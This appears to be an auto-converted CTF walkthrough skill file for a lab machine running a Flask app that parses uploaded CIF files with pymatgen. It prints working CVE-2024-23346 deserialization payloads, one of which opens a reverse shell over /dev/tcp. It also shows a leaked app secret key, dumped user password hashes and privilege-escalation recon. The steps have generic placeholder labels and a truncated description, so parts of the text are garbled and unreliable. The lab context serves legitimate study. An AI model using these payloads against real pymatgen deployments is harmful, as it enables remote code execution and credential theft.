---
id: challenge-walkthrough-c7defe
name: Walkthrough (2b8af2)
description: 1,Recon port scan: 22/tcp ssh 5000/tcp upnp Server: Werkzeug/3.0.3 Python/3.9.5 We can register into the account and we find a upload page for us. And we have known the uploaded file is a cif file, and the server is powered by python, then we can search them and find some interesting vunlers. CVE-2024-23346: Arbitrary Code Execution in Pymatgen via Insecure Deserialization https://ethicalhacking.uk/cve-2024-23346-arbitrary-code-execution-in-pymatgen-via-insecure/#gsc.tab=0 It seems be a RCE for us to exploit it. And the page of github has given us the poc to check this vulner https://github.co
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [ffuf, dirb, curl, python, file, git]
artifacts: [.db]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-156e006f2ae2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-156e006f2ae2.json` (`TECH-5576E70FDA47AD3D`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: data_5yOhtAoR _audit_creation_date 2018-06-08 _audit_creation_method "Pymatgen CIF Parser Arbitrary Code Execution Exploit" loop_ _parent_propagation_vector.id _parent_propagation_vector.kxkykz k1 [0 0 0] _space_group_magn.transform_BNS_Pp_abc 'a,b,[d for d in ().__class__.__mro__[1].__getattribute__ ( *[().__class__.__mro__[1]]+["__sub" + "classes__"]) () if d.__name__ == "BuiltinImporter"][0].load_module ("os").system ("touch pwned");0,0,0' _space_group_magn.number_BNS 62.448 _space_group_magn.name_BNS "P n' m a' "

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: data_5yOhtAoR _audit_creation_date 2018-06-08 _audit_creation_method "Pymatgen CIF Parser Arbitrary Code Execution Exploit" loop_ _parent_propagation_vector.id _parent_propagation_vector.kxkykz k1 [0 0 0] _space_group_magn.transform_BNS_Pp_abc 'a,b,[d for d in ().__class__.__mro__[1].__getattribute__ ( *[().__class__.__mro__[1]]+["__sub" + "classes__"]) () if d.__name__ == "BuiltinImporter"][0].load_module ("os").system ("/bin/bash -c '/bin/sh -i >& /dev/tcp/{target_ip}/443 0>&1'");0,0,0' _space_group_magn.number_BNS 62.448 _space_group_magn.name_BNS "P n' m a' "

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: app = Flask(__name__) app.config['SECRET_KEY'] = 'MyS3cretCh3mistry4PP' app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///database.db' app.config['UPLOAD_FOLDER'] = 'uploads/' app.config['ALLOWED_EXTENSIONS'] = {'cif'} db = SQLAlchemy(app) login_manager = LoginManager(app) login_manager.login_view = 'login

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: sqlite3 database.db select * from user; 1|admin|2861debaf8d99436a10ed6f75a252abf 2|app|197865e46b878d9e74a0346b6d59886a 3|rosa|63ed86ee9f624c7b14f1d4f43dc251a5

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** sudo -l [sudo] password for rosa: Sorry, user rosa may not run sudo on chemistry.

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: netstat -ntlp (Not all processes could be identified, non-owned process info will not be shown, you would have to be root to see it all.) Active Internet connections (only servers) Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name tcp 0 0 0.0.0.0:5000 0.0.0.0:* LISTEN - tcp 0 0 127.0.0.1:8080 0.0.0.0:* LISTEN - tcp 0 0 {target_ip}:53 0.0.0.0:* LISTEN - tcp 0 0 0.0.0.0:22 0.0.0.0:* LISTEN - tcp6 0 0 :::22 :::* LISTEN -

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
